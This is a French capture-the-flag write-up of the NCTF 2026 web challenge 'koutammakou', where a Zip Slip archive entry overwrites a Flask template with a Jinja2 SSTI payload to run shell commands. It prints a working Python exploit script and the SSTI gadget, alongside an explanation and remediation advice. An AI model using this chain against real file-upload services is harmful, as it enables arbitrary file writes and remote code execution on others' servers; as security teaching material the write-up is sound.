---
title: "NCTF 2026 : koutammakou (Zip Slip vers écrasement de template et SSTI/RCE)"
description: "Une archive ZIP piégée écrase un template, et le template exécute du code."
date: 2026-11-30 09:20:00 +0000
categories: [Writeups, NCTF 2026]
hidden: true
tags: [ctf, nctf, web]
---

## Résumé du challenge

| Attribut | Détails |
|:---|:---|
| **Événement** | NCTF 2026 (CTF national du Togo) |
| **Catégorie** | Web |
| **Flag** | `NCTF{345d80c1ed14ab153423efa8}` |
| **Résolu par** | **5KY11D01** |

---

![koutammakou : aperçu](/assets/img/posts/nctf/nctf-koutammakou-01-brief.svg){: .shadow .rounded-10 }


### Write-up de koutammakou

« koutammakou » est un service de partage de fichiers : il accepte une **archive ZIP**, l'extrait, et sert les fichiers extraits. Le flag est sur le serveur.

Points d'entrée : `POST /api/upload` (multipart, champ `file`) extrait dans `/app/uploads/<id>/` et sert via `/uploads/<id>/<nom>` ; `GET /`.

#### Compréhension de la faille (Zip Slip)

Une archive ZIP peut contenir des entrées dont le **nom contient `../`**. Si le code d'extraction fait naïvement « dossier de destination + nom de l'entrée » sans normaliser ni valider, une entrée nommée `../../templates/index.html` est écrite **en dehors** du dossier d'extraction. C'est le **Zip Slip** : une **écriture arbitraire de fichier**.

Confirmation et cartographie :

- une entrée `../MARK0.txt` s'écrit dans `/app/uploads/MARK0.txt` (lisible via `/uploads/MARK0.txt`) ;
- depuis `/app/uploads/<id>/`, remonter de `../../` mène à `/app/` (racine de l'app Flask : `templates/`, `static/`, `app.py`) ;
- note : un ZIP de **symlinks** ne donne rien ici, car `zipfile` (Python) matérialise le lien en **fichier texte** contenant le chemin cible, pas son contenu.

#### Exploitation : écrasement de template + SSTI

L'app Flask rend `templates/index.html` avec Jinja2. En **écrasant** ce template par une charge **SSTI** (Server-Side Template Injection), on obtient l'exécution de code au prochain `GET /`.

{% raw %}
```python
import zipfile, io, requests
BASE="https://<instance>"
payload = (
  "<!DOCTYPE html><html><head><title>Koutammakou</title></head><body>\n"
  "FLAG1:[{{ cycler.__init__.__globals__.os.popen('cat /app/flag.txt').read() }}]\n"
  "FLAG2:[{{ cycler.__init__.__globals__.os.popen('cat /flags/flag.txt').read() }}]\n"
  "FIND:[{{ cycler.__init__.__globals__.os.popen('find / -iname flag* 2>/dev/null').read() }}]\n"
  "</body></html>")
buf=io.BytesIO()
z=zipfile.ZipFile(buf,'w',zipfile.ZIP_DEFLATED)
z.writestr('../../templates/index.html', payload)   # <-- Zip Slip
z.writestr('readme.txt','hi')
z.close()
requests.post(f"{BASE}/api/upload",
              files={'file':('x.zip', buf.getvalue(), 'application/zip')})
print(requests.get(f"{BASE}/").text)                 # déclenche la SSTI
```
{% endraw %}

Le gadget `cycler.__init__.__globals__.os.popen(...)` récupère le module `os` depuis les globals d'un objet Jinja intégré, puis exécute une commande shell. Le `find` révèle que le flag est dans **`/flags/flag.txt`** (`/app/flag.txt` était vide).

#### La logique derrière le challenge

Le challenge enchaîne **deux failles** pour passer d'un simple upload à l'exécution de code, ce qui est typique des scénarios réels. La première, **Zip Slip**, exploite une hypothèse erronée du développeur : « le nom d'un fichier dans un ZIP est un simple nom ». En réalité c'est une **donnée contrôlée par l'attaquant**, qui peut contenir des séquences de traversée. On gagne ainsi une **écriture arbitraire**. La seconde, **SSTI**, transforme cette écriture en **RCE** : parce que l'application fait confiance au contenu de ses templates (légitimement, ils sont censés venir du développeur), écraser un template revient à injecter du code côté serveur. La morale : une primitive « écriture de fichier » est presque toujours équivalente à une exécution de code si l'attaquant peut viser un fichier interprété (template, `.py`, `.htaccess`, tâche cron, clé SSH, etc.).

#### Comment corriger

À l'extraction, **ne jamais concaténer aveuglément** le nom de l'entrée : normaliser le chemin (`os.path.realpath`) et **vérifier qu'il reste à l'intérieur** du dossier cible (`dest`), rejeter toute entrée contenant `..`, les chemins absolus et les symlinks. En Python : refuser si `not os.path.realpath(os.path.join(dest, name)).startswith(os.path.realpath(dest)+os.sep)`. Idéalement, extraire dans un **répertoire jetable isolé**, sans droit d'écriture sur le code de l'app, et servir les fichiers depuis un **stockage dédié** (hors de `/app`). Contre la SSTI, ne jamais rendre comme template un contenu d'origine utilisateur : utiliser un **sandbox** Jinja (`SandboxedEnvironment`) et traiter les uploads comme des **données statiques** (téléchargées, jamais interprétées). Enfin, appliquer le **moindre privilège** (process non-root, système de fichiers en lecture seule sauf le dossier d'uploads) limite fortement l'impact même si une écriture arbitraire survient.


![koutammakou : exécution](/assets/img/posts/nctf/nctf-koutammakou-02-run.svg){: .shadow .rounded-10 }

---

*Challenge résolu par **5KY11D01***
